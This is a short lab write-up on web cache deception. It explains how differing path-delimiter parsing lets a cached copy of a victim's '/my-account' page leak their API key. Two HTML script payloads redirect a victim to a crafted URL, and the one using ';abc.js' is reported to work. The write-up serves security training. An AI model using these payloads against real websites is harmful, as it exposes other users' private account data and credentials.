## Lab #2 - Exploiting path delimiters for web cache deception

### Target 
Exploit the Web Cache Deception and retrieve another user's `API Key`

### Analysis
Same idea as in **Lab #1**, except that we don't know which delimiter is interpreted by the server as delimiter.

The goal is to see how the origin server parses the path, so you can later find characters that truncate or delimit the path on the server but not on the cache (the core idea behind web cache deception). 

Example, consider the payload `/settings/users/list;aaa.js`. The origin server uses `;` as a delimiter:

- The cache interprets the path as: `/settings/users/list;aaa.js`
- The origin server interprets the path as: `/settings/users/list`


### Testing for Web Cache Deception

1. Login with account and send requests to `/my-account`
	- Use **Burp Intruder** to pass a list of delimiters and try a loop that successfully returns a `200` response
2. Experiment returned `;` and `?`

### Exploit 1
```html
<script>document.location="https://exploit-0a6c00be0429abf780fc9dc2019f0057.exploit-server.net/my-account?abc.js"</script>
```
But it didn't work

### Exploit 2
```html
<script>document.location="https://exploit-0a6c00be0429abf780fc9dc2019f0057.exploit-server.net/my-account;abc.js"</script>
```
It did work!
	